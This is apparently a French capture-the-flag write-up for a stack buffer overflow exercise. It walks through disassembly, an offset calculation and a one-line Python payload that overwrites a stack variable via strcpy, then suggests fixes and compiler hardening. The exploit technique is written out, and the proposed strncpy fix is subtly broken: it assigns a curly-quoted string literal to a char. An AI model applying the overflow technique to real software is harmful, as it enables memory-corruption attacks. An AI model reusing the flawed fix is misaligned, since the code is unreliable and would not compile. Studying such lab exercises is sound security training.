
# ex01 - Débordement de tampon argv pour modifier une variable

## 📜 Présentation

Dans ce défi, le binaire copie `argv[1]` dans un tampon de pile sans vérification des limites. 
En débordant le tampon, nous écrasons une variable spécifique de la pile (`modified`) avec une valeur requise, ce qui déclenche le message de réussite :

```
vous avez correctement attribué la bonne valeur à la variable
```

---

## 🔍 Analyse de la vulnérabilité

### Extrait clé du désassemblage
```asm
0x0804848f <+43>:   movl   $0x0,0x5c(%esp)           ; modified = 0
...
0x0804849b <+55>:   lea    0x1c(%esp),%eax           ; buffer = esp + 0x1c
0x080484a2 <+62>:   call   0x8048368 <strcpy@plt>    ; strcpy(buffer, argv[1])
...
0x080484a7 <+67> :   mov    0x5c(%esp),%eax           ; chargement modifié
0x080484ab <+71> :   cmp    $0x61626364,%eax          ; comparaison avec 0x61626364
0x080484b0 <+76> :   jne    0x80484c0 <main+92>       ; si différent, échec
```

### Observations
- **Début du tampon** : `esp + 0x1c`
- **Variable cible (`modified`)** : `esp + 0x5c`
- **Décalage** : `0x5c - 0x1c = 0x40 = 64 octets`
- **Valeur requise** : `0x61626364` = `« abcd »` en ASCII, mais **little-endian** en mémoire → octets `« dcba »`

---

## 🧪 Étapes d'exploitation

### 1. Déterminer le décalage
À partir du désassemblage :
```
décalage = 0x5c - 0x1c = 64 octets
```

### 2. Créer la charge utile
Nous remplissons 64 octets avec des données inutiles (« A ») puis ajoutons « dcba » pour définir « modified » à « 0x61626364 ».

### 3. Exécuter l'exploit
```bash
$ python -c "print 'A' * 64 + 'dcba'" | xargs ./bin 
```

### 4. Résultat
```
you have correctly got the variable to the right value
```

---

## 🛠️ Correction suggérée

### Cause principale
`strcpy` n'est pas sûr car il ne vérifie **pas** la taille du tampon de destination. Il peut déborder dans les variables adjacentes de la pile.

### Correction source
Remplacer :
```c
strcpy(buffer, argv[1]);
```
Par une alternative **limitée** :
```c
strncpy(buffer, argv[1], sizeof(buffer) - 1);
buffer[sizeof(buffer) - 1] = “\0”;
```
Cela garantit que la taille du tampon n'est pas dépassée lors de la copie, empêchant ainsi le remplacement.

### Défenses au moment de la compilation
Ajoutez des indicateurs de renforcement du compilateur :
```bash
gcc -fstack-protector-strong -D_FORTIFY_SOURCE=2 -O2 -o bin ex01.c
```
Activez également :
- **NX stack** (pile non exécutable)
- **RELRO** (relocalisations en lecture seule)
- **PIE** (exécutable indépendant de la position)

---

## ✅ Conclusion
Nous avons exploité un débordement de tampon classique basé sur la pile via `argv[1]` et `strcpy` pour modifier la valeur d'une variable. 
La solution consiste à remplacer les fonctions non sécurisées par des alternatives avec vérification des limites et à activer les fonctionnalités de renforcement du compilateur.
